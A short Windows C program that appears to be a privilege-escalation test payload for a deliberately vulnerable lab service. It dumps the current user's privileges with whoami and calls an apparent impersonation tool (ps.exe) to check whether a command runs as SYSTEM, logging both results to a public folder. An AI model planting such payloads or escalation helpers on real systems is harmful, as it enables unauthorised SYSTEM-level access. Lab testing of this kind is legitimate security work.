#include <windows.h>
#include <stdlib.h>

int main(void) {
    system("cmd.exe /c whoami /all > C:\\Users\\Public\\imp_whoami.txt 2>&1");
    system("cmd.exe /c C:\\ProgramData\\VulnImpSvc\\ps.exe -c \"cmd.exe /c whoami > C:\\Users\\Public\\imp_system.txt 2>&1\"");
    Sleep(5000);
    return 0;
}
